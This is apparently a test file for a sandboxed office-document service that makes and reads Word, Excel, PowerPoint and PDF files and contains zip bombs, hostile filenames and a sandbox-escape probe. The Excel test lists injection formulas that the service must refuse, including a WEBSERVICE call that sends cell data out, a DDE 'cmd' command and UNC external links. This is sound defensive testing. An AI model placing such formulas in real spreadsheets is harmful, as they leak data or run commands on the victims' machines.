// The boxed program that opens and makes documents. Every made file is opened again with a different reader where there is
// one, and hostile files must end the box, never the program that started it.
import assert from 'node:assert/strict'
import { copyFileSync, mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import path from 'node:path'
import { test } from 'node:test'
import JSZip from 'jszip'
import { PDFDocument } from 'pdf-lib'
import * as XLSX from 'xlsx'

import { boxOf } from '../../../lib/coworkers/file-kinds'
import { cleanName, typeOf } from '../../../lib/coworkers/files'
import { Office, type OfficeWork } from '../../../lib/coworkers/office'
import { nextMove } from '../../../lib/coworkers/words'

const root = process.cwd()
export const officeConfig = { box: path.join(root, 'coworkers/office/box.mjs'), readable: ['coworkers/office', 'node_modules', 'lib/fonts'].flatMap((p) => [path.join(root, p, '*'), path.join(realpathSync(path.join(root, p)), '*')]) }
const office = new Office(officeConfig)
const ok = async (w: OfficeWork) => { const a = await office.open(w); assert.ok(a.ok, JSON.stringify(a)); return a.value }
const why = async (w: OfficeWork, o = office) => { const a = await o.open(w); assert.equal(a.ok, false, 'should be refused'); return a.ok ? '' : a.why }
const make = async (type: 'word' | 'excel' | 'slides' | 'pdf', spec: unknown) => Buffer.from((await ok({ do: 'make', type, spec })).bytes as Uint8Array)
const read = async (bytes: Uint8Array, name = 'x.txt') => { const t = typeOf(name, Buffer.from(bytes)); assert.ok('type' in t, JSON.stringify(t)); return await ok({ do: 'read', type: boxOf(t.type), bytes }) as { text: string; notes: string[]; pages?: number } }

const BLOCKS = [
  { kind: 'heading', level: 1, text: 'Scope & fees <draft>' }, { kind: 'text', text: 'First line\nसेटबैक 3 मीटर, ₹ 12,00,000' },
  { kind: 'list', numbered: true, items: ['Survey', 'Drawings'] }, { kind: 'list', numbered: true, items: ['Again one'] },
  { kind: 'table', rows: [['Item', 'Area'], ['Garage', '24.5 m²']] }, { kind: 'page-break' }, { kind: 'heading', level: 2, text: 'Last page' },
]
const DOC = { title: 'Proposal', letterhead: { top: 'Acme Architects', bottom: 'Hyderabad' }, blocks: BLOCKS }
const WORDS = ['Scope & fees <draft>', 'सेटबैक', '12,00,000', 'Survey', 'Garage', '24.5 m²', 'Last page']

test('Word: made, then read back with everything in it', async () => {
  const b = await make('word', DOC)
  assert.deepEqual(typeOf('a.exe', b), { type: 'docx' })
  const r = await read(b)
  for (const w of WORDS) assert.ok(r.text.includes(w), `${w} is missing in: ${r.text}`)
  const x = await (await JSZip.loadAsync(b)).file('word/document.xml')!.async('string')
  assert.equal((x.match(/<w:tbl>/g) ?? []).length, 1)
  assert.equal(new Set([...x.matchAll(/<w:numId w:val="(\d+)"/g)].map((m) => m[1])).size, 2, 'the second list starts at 1 again')
  const head = await (await JSZip.loadAsync(b)).file('word/header1.xml')!.async('string')
  assert.ok(head.includes('Acme Architects'))
})

test('PDF: made with Hindi, read back, two pages; letters it cannot print are refused, not shown as boxes', async () => {
  const b = await make('pdf', DOC)
  const r = await read(b)
  assert.equal(r.pages, 2)
  for (const w of ['Survey', 'Garage', 'Last page', 'Acme Architects', 'Hyderabad', '1 / 2', '2 / 2']) assert.ok(r.text.includes(w), `${w} is missing in: ${r.text}`)
  // Words can be in the file and still be printed off the page.
  const { default: parse } = await import('pdf-parse/lib/pdf-parse.js') as unknown as { default: (b: Uint8Array, o: object) => Promise<unknown> }
  let words = 0
  const off: string[] = [] // gathered, because the reader swallows errors thrown inside it
  await parse(new Uint8Array(b), { pagerender: async (p: { getTextContent: () => Promise<{ items: Array<{ str: string; transform: number[] }> }> }) => {
    for (const i of (await p.getTextContent()).items) { words++; if (!(i.transform[4]! >= 20 && i.transform[4]! < 580 && i.transform[5]! >= 20 && i.transform[5]! < 825)) off.push(`${i.str} at ${i.transform.slice(4)}`) }
    return ''
  } })
  assert.ok(words > 15)
  assert.deepEqual(off, [])
  assert.equal(await why({ do: 'make', type: 'pdf', spec: { ...DOC, title: 'తెలుగు' } }), 'pdf-cannot-show-these-letters')
})

test('Excel: numbers stay numbers, formulas stay formulas, text that looks like a formula stays text', async () => {
  const b = await make('excel', { sheets: [{ name: 'Fees', rows: [['Item', 'Amount', 'OK'], ['Survey', 1200.5, true], ['=1+1', 300, null], ['Total', { formula: '=SUM(B2:B3)' }, false]] }, { name: 'Two', rows: [['a']] }] })
  const w = XLSX.read(b, { type: 'buffer', cellFormula: true, sheetStubs: true })
  const s = w.Sheets.Fees!
  assert.deepEqual([w.SheetNames, s.B2!.v, s.C2!.v, s.A3!.t, s.A3!.v, s.A3!.f, s.B4!.f], [['Fees', 'Two'], 1200.5, true, 's', '=1+1', undefined, 'SUM(B2:B3)'])
  const zip = await JSZip.loadAsync(b)
  assert.match(await zip.file('xl/workbook.xml')!.async('string'), /fullCalcOnLoad="1"/)
  const sheet = await zip.file('xl/worksheets/sheet1.xml')!.async('string')
  assert.match(sheet, /state="frozen"/)
  assert.match(sheet, /<row r="1"[^>]*><c s="1"/)
  assert.match((await read(b)).text, /B4: .*\(=SUM\(B2:B3\)\)/)
  for (const f of ['=WEBSERVICE("http://x.example/"&A1)', "=cmd|'/c calc'!A0", '=HYPERLINK("http://x")', '=[other.xlsx]S!A1', "='\\\\srv\\a\\[b.xlsx]S'!A1", '=webservice (A1)'])
    assert.equal(await why({ do: 'make', type: 'excel', spec: { sheets: [{ name: 'S', rows: [[{ formula: f }]] }] } }), 'formula-reaches-outside', f)
})

test('PowerPoint: slides, table and notes come back in order', async () => {
  const b = await make('slides', { title: 'Site options', slides: [{ title: 'Option A', points: ['North light', 'Two floors'], table: [['Cost', 'Weeks'], ['12', '8']], notes: 'Say the cost first' }, { title: 'Option B', points: ['Courtyard'], table: null, notes: '' }] })
  const r = await read(b)
  assert.equal(r.pages, 3)
  assert.match(r.text, /slide 1\]\nSite options[\s\S]*slide 2\]\nOption A\nNorth light\nTwo floors[\s\S]*Weeks[\s\S]*\[notes\] Say the cost first[\s\S]*slide 3\]\nOption B\nCourtyard/)
})

test('PDF work: join, pick pages, turn, stamp, number, fill', async () => {
  const one = async (n: number, label: string) => { const d = await PDFDocument.create(); for (let i = 1; i <= n; i++) d.addPage([400, 600]).drawText(`${label}${i}`, { x: 50, y: 500 }); return d.save() }
  const pdf = async (what: 'merge' | 'pages' | 'rotate' | 'mark' | 'fill', files: Uint8Array[], options: unknown) => (await ok({ do: 'pdf', what, files, options })).bytes as Uint8Array
  const [a, b] = [await one(2, 'A'), await one(1, 'B')]
  const words = async (x: Uint8Array) => (await read(x)).text.replace(/\[page \d+\]/g, '').split(/\s+/).filter(Boolean)
  const joined = await pdf('merge', [a, b], {})
  assert.deepEqual(await words(joined), ['A1', 'A2', 'B1'])
  assert.deepEqual(await words(await pdf('pages', [joined], { pages: [3, 1] })), ['B1', 'A1'])
  assert.equal(await why({ do: 'pdf', what: 'pages', files: [a], options: { pages: [3] } }), 'no-such-page')
  const turned = await PDFDocument.load(await pdf('rotate', [a], { pages: [2], turn: 90 }))
  assert.deepEqual(turned.getPages().map((p) => p.getRotation().angle), [0, 90])
  const marked = (await read(await pdf('mark', [a], { text: 'DRAFT', numbers: true }))).text
  assert.ok(marked.includes('DRAFT') && marked.includes('2 / 2'), marked)
  const f = await PDFDocument.create()
  const page = f.addPage([400, 600])
  f.getForm().createTextField('owner').addToPage(page, { x: 50, y: 500 })
  f.getForm().createCheckBox('agree').addToPage(page, { x: 50, y: 400 })
  const z = f.getForm().createDropdown('zone'); z.addOptions(['R1', 'R2']); z.addToPage(page, { x: 50, y: 300 })
  const form = await f.save()
  const filled = await pdf('fill', [form], { values: { owner: 'Leela', agree: 'yes', zone: 'R2' } })
  const fields = async (x: Uint8Array) => (await ok({ do: 'fields', bytes: x })).fields as Array<{ name: string; type: string; value: string; options?: string[] }>
  assert.deepEqual((await fields(form)).map((x) => [x.name, x.type]), [['owner', 'text'], ['agree', 'tick'], ['zone', 'choice']])
  assert.deepEqual((await fields(filled)).slice(0, 2).map((x) => x.value), ['Leela', 'yes'])
  for (const [v, w] of [[{ ghost: 'x' }, 'no-such-field: ghost'], [{ zone: 'R9' }, 'cannot-fill: zone'], [{ agree: 'maybe' }, 'ticks-are-yes-or-no']] as const) assert.equal(await why({ do: 'pdf', what: 'fill', files: [form], options: { values: v } }), w)
})

test('compare: what went and what came, checked against a slow but sure way on random texts', async () => {
  let seed = 7
  const r = (n: number) => { seed = (seed * 48271) % 2147483647; return seed % n }
  for (let i = 0; i < 40; i++) {
    const [a, b] = [0, 1].map(() => Array.from({ length: r(9) }, () => 'abcd'[r(4)]!)) as [string[], string[]]
    const c = (await ok({ do: 'compare', a: a.join('\n'), b: b.join('\n') })).changes as Array<{ put?: string; taken?: string; line: number }>
    // Longest shared part, the plain way.
    const L = Array.from({ length: a.length + 1 }, () => new Array<number>(b.length + 1).fill(0))
    for (let x = 1; x <= a.length; x++) for (let y = 1; y <= b.length; y++) L[x]![y] = a[x - 1] === b[y - 1] ? L[x - 1]![y - 1]! + 1 : Math.max(L[x - 1]![y]!, L[x]![y - 1]!)
    assert.equal(c.length, a.length + b.length - 2 * L[a.length]![b.length]!, `${a} -> ${b}: ${JSON.stringify(c)}`)
    const kept = a.filter((_x, n) => !c.some((k) => k.taken !== undefined && k.line === n + 1))
    assert.deepEqual(kept, b.filter((_x, n) => !c.some((k) => k.put !== undefined && k.line === n + 1)))
  }
})

test('hidden things in a file are told, not passed over', async () => {
  const b = await make('word', DOC)
  const z = await JSZip.loadAsync(b)
  const x = await z.file('word/document.xml')!.async('string')
  z.file('word/document.xml', x.replace('</w:body>', '<w:p><w:r><w:rPr><w:vanish/></w:rPr><w:t>pay the other account</w:t></w:r></w:p><w:p><w:ins w:id="9" w:author="x"><w:r><w:t>new</w:t></w:r></w:ins></w:p></w:body>'))
  assert.deepEqual((await read(await z.generateAsync({ type: 'nodebuffer' }))).notes, ['This document has tracked changes that are not settled.', 'This document has hidden text.'])
  const w = XLSX.utils.book_new()
  XLSX.utils.book_append_sheet(w, XLSX.utils.aoa_to_sheet([['a']]), 'Seen'); XLSX.utils.book_append_sheet(w, XLSX.utils.aoa_to_sheet([['b']]), 'Secret')
  w.Workbook = { Sheets: [{ Hidden: 0 }, { Hidden: 1 }] }
  assert.deepEqual((await read(XLSX.write(w, { type: 'buffer', bookType: 'xlsx' }) as Buffer)).notes, ['The sheet "Secret" is hidden.'])
  const scan = await PDFDocument.create(); scan.addPage(); assert.match((await read(await scan.save())).notes[0]!, /1 of 1 pages hold no text/)
})

test('broken, huge, slow and hostile files end the box, and the next file still works', async () => {
  const good = await make('word', DOC)
  assert.equal(await why({ do: 'read', type: 'docx', bytes: good.subarray(0, 900) }), 'cannot-be-opened')
  assert.equal(await why({ do: 'read', type: 'pdf', bytes: Buffer.from('%PDF-1.7 nothing') }), 'cannot-be-opened')
  const bomb = new JSZip()
  bomb.file('word/document.xml', Buffer.alloc(220 * 1024 * 1024)); bomb.file('[Content_Types].xml', '<x/>')
  assert.equal(await why({ do: 'read', type: 'docx', bytes: await bomb.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' }) }), 'too-big-inside')
  assert.equal(await why({ do: 'read', type: 'txt', bytes: Buffer.alloc(3_000_000, 97) }), 'too-much-text')
  assert.equal(await why({ do: 'read', type: 'pdf', bytes: good }, new Office({ ...officeConfig, timeoutMs: 5 })), 'took-too-long')
  // 80 MB of words in 16 MB of memory: only the box runs out, never the program around it.
  const wide = new JSZip()
  wide.file('word/document.xml', Buffer.alloc(80 * 1024 * 1024, 120)); wide.file('[Content_Types].xml', '<x/>')
  assert.equal(await why({ do: 'read', type: 'docx', bytes: await wide.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' }) }, new Office({ ...officeConfig, memoryMb: 16 })), 'cannot-be-opened')
  const many = Array.from({ length: 6 }, () => read(good))
  assert.equal((await Promise.all(many)).length, 6)
})

test('the box can write nothing, start nothing, read nothing else and sees no settings', async () => {
  process.env.COWORKERS_TEST_SECRET = 'must-not-be-seen'
  const seen = await new Promise<Record<string, string>>((done, bad) => {
    void import('node:child_process').then(({ fork }) => {
      // The same start as office.ts, with a box that tries everything.
      const src = readFileSync(path.join(root, 'lib/coworkers/office.ts'), 'utf8')
      assert.match(src, /env: \{\} as/)
      assert.match(src, /'--permission'/)
      const c = fork(path.join(root, 'tests/coworkers-lab/bad-box.mjs'), [root], { env: {} as NodeJS.ProcessEnv, stdio: ['ignore', 'ignore', 'inherit', 'ipc'], execArgv: ['--permission', ...officeConfig.readable.map((p) => `--allow-fs-read=${p}`), `--allow-fs-read=${path.join(root, 'tests/coworkers-lab/bad-box.mjs')}`] })
      c.once('message', (m) => { c.kill(); done(m as Record<string, string>) }); c.once('error', bad)
    })
  })
  delete process.env.COWORKERS_TEST_SECRET
  assert.deepEqual(seen, { write: 'ERR_ACCESS_DENIED', read: 'ERR_ACCESS_DENIED', start: 'ERR_ACCESS_DENIED', thread: 'ERR_ACCESS_DENIED', secret: 'none' })
})

test('a file is what its bytes say, and its name can do no harm', () => {
  const b = (s: string) => Buffer.from(s, 'latin1')
  const t = (name: string, x: Buffer) => { const r = typeOf(name, x); return 'type' in r ? r.type : r.why }
  assert.deepEqual([t('a.pdf', b('MZ\0\0')), t('a.txt', b('\xd0\xcf\x11\xe0')), t('a.docx', b('PK\x03\x04 word/document.xml word/vbaProject.bin')), t('a.docx', b('PK\x03\x04 other')), t('plan.csv', b('a,b')), t('run.bat', b('del')), t('x', Buffer.alloc(0)), t('x.txt', b('\xff\xfea\0')), t('x.txt', b('caf\xe9')), t('x', Buffer.alloc(20 * 1024 * 1024 + 1, 97))],
    ['unknown-type', 'unknown-type', 'docm', 'unknown-type', 'csv', 'txt', 'empty', 'txt', 'unknown-type', 'too-big'])
  for (const [from, type, to] of [['..\\..\\Start\\run.bat', 'txt', 'run.bat.txt'], ['invoice\u202Efdp.exe', 'pdf', 'invoicefdp.exe.pdf'], ['con.txt', 'txt', 'file con.txt'], ['  .. ', 'pdf', 'file.pdf'], ['a:b*?.docx', 'docx', 'ab.docx'], ['नक्शा.pdf', 'pdf', 'नक्शा.pdf'], ['x'.repeat(300), 'pdf', `${'x'.repeat(100)}.pdf`]] as const) assert.equal(cleanName(from, type), to)
})

test('when the program itself is broken it says so, and never blames the file or the words', async () => {
  const spec = { title: 'Letter', letterhead: null, blocks: [{ kind: 'text', text: 'Hello' }] }
  const make = { do: 'make', type: 'word', spec } as never
  // It is not there; it may not read its own parts; it may not read what it makes Word files with.
  for (const cfg of [{ box: path.join(root, 'coworkers/office/nothing.mjs'), readable: [path.join(root, 'coworkers/office/*')] }, { box: path.join(root, 'coworkers/office/box.mjs'), readable: [path.join(root, 'nowhere/*')] }, { box: path.join(root, 'coworkers/office/box.mjs'), readable: [path.join(root, 'coworkers/office/*')] }])
    assert.deepEqual(await new Office({ ...cfg, againAfterMs: [1] }).open(make), { ok: false, why: 'office-not-working' })
  assert.match(nextMove('office-not-working'), /not running right now/)
  assert.match(nextMove('could-not-be-made'), /plainer content/)
  const made = await office.open({ do: 'make', type: 'word', spec: { ...spec, blocks: null } } as never)
  assert.deepEqual(made, { ok: false, why: 'could-not-be-made' })
})

test('a program that cannot start for a moment is started again; a stop ends the waiting', async () => {
  const dir = realpathSync(mkdtempSync(path.join(tmpdir(), 'cw-office-')))
  try {
    const box = path.join(dir, 'box.mjs')
    const cfg = { box, readable: [path.join(dir, '*')] }
    const works = path.join(dir, 'works.mjs')
    writeFileSync(works, "process.send('ready'); process.on('message', () => process.send({ ok: true, value: { made: 1 } }))")
    const soon = new Office({ ...cfg, againAfterMs: [300, 300, 300, 3000] }).open({ do: 'read' } as never)
    setTimeout(() => copyFileSync(works, box), 200)
    assert.deepEqual(await soon, { ok: true, value: { made: 1 } })
    rmSync(box)
    const stop = new AbortController()
    const t0 = Date.now()
    setTimeout(() => stop.abort(), 600)
    assert.equal((await new Office({ ...cfg, againAfterMs: [60_000] }).open({ do: 'read' } as never, stop.signal)).ok, false)
    assert.ok(Date.now() - t0 < 10_000)
  } finally { rmSync(dir, { recursive: true, force: true }) }
})
